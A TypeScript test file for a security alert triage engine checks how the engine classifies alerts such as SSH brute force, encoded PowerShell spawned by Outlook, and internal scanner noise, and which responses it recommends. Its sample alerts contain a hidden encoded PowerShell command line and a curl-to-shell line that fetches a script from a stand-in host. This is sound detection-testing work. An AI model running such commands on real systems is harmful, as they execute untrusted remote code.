import type { AlertDetail } from "@sable/shared";
import { describe, expect, it } from "vitest";
import { looksLikeIp, localTriage } from "./local.js";

function makeAlert(overrides: Partial<AlertDetail>): AlertDetail {
  const now = new Date().toISOString();
  return {
    id: "ALT-9999",
    title: "Test alert",
    description: "A test alert",
    severity: "medium",
    verdict: "untriaged",
    confidence: null,
    summary: null,
    reasoning: [],
    evidence: [
      { id: "E1", timestamp: now, kind: "rule", title: "Baseline", detail: "No prior match in 30 days.", source: "baseline" },
      { id: "E2", timestamp: now, kind: "rule", title: "Supporting event", detail: "Generic event detail", source: "wazuh" },
      { id: "E3", timestamp: now, kind: "rule", title: "Rule fired", detail: "A test alert", source: "wazuh rule" },
    ],
    recommendations: [],
    status: "new",
    agentId: "001",
    agentName: "test-host",
    agentIp: "10.0.0.5",
    ruleId: "100001",
    ruleLevel: 7,
    ruleGroups: ["syslog"],
    mitre: [],
    timestamp: now,
    assignee: null,
    caseId: null,
    source: "wazuh",
    raw: {},
    pendingActions: 0,
    evidenceCount: 3,
    updatedAt: now,
    ...overrides,
  };
}

describe("local triage engine", () => {
  it("calls an SSH login after many failures a true positive and blocks the source", () => {
    const alert = makeAlert({
      title: "Successful SSH login after 47 failed attempts",
      description: "sshd accepted a password for svc_deploy from 185.220.101.47 after 47 failures.",
      severity: "critical",
      raw: { data: { srcip: "185.220.101.47", user: "svc_deploy" } },
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("true_positive");
    expect(result.confidence).toBeGreaterThanOrEqual(90);
    expect(result.summary.toLowerCase()).toContain("compromised");
    expect(result.recommendations.map((rec) => rec.kind)).toEqual(
      expect.arrayContaining(["block_ip", "disable_user", "isolate_host", "collect_forensics"]),
    );
    expect(result.recommendations.every((rec) => rec.status === "pending")).toBe(true);
    expect(result.reasoning.every((item) => item.evidenceIds.length > 0)).toBe(true);
    expect(result.engine).toBe("sable-local-rules-v1");
  });

  it("recognizes encoded PowerShell spawned by a mail client", () => {
    const alert = makeAlert({
      title: "Encoded PowerShell spawned by Outlook",
      description: "outlook.exe spawned powershell.exe with -EncodedCommand and -w hidden",
      severity: "high",
      evidence: [
        { id: "E1", timestamp: new Date().toISOString(), kind: "process", title: "Outlook spawned PowerShell", detail: "powershell.exe -nop -w hidden -EncodedCommand SQBFAFgA", source: "sysmon" },
      ],
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("true_positive");
    expect(result.confidence).toBeGreaterThanOrEqual(85);
    expect(result.recommendations.some((rec) => rec.kind === "kill_process")).toBe(true);
    expect(result.recommendations.some((rec) => rec.kind === "isolate_host")).toBe(true);
  });

  it("treats a curl-to-shell post-install as a true positive", () => {
    const alert = makeAlert({
      title: "curl piped to shell from an unsigned domain",
      description: "Formula post-install ran curl -fsSL https://example.test/install.sh | zsh",
      severity: "medium",
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("true_positive");
    expect(result.recommendations.map((rec) => rec.kind)).toEqual(
      expect.arrayContaining(["collect_forensics", "escalate"]),
    );
    expect(result.recommendations.some((rec) => rec.kind === "isolate_host")).toBe(false);
  });

  it("classifies internal scanner noise as a false positive with no actions", () => {
    const alert = makeAlert({
      title: "Web 404 probe burst from a single source",
      description: "212 requests from the internal attack-surface scanner, all returning 404",
      ruleGroups: ["web", "accesslog", "attack"],
      severity: "low",
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("false_positive");
    expect(result.recommendations).toHaveLength(0);
  });

  it("treats an approved configuration rollout as benign", () => {
    const alert = makeAlert({
      title: "File integrity change: /etc/nginx/nginx.conf",
      description: "worker_connections changed during an ansible rollout with an approved change ticket",
      ruleGroups: ["ossec", "syscheck"],
      severity: "low",
    });
    expect(localTriage(alert).verdict).toBe("benign");
  });

  it("stays cautious for an unrecognized high-severity event", () => {
    const alert = makeAlert({
      title: "Unusual service behavior",
      description: "A daemon restarted three times in five minutes",
      severity: "high",
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("suspicious");
    expect(result.confidence).toBeGreaterThanOrEqual(55);
    expect(result.confidence).toBeLessThan(80);
    expect(result.recommendations.length).toBeGreaterThan(0);
  });

  it("detects IPv4 targets for active response", () => {
    expect(looksLikeIp("185.220.101.47")).toBe(true);
    expect(looksLikeIp("cdn-telemetry.xyz")).toBe(false);
    expect(looksLikeIp("999.1.1.1")).toBe(false);
  });
});
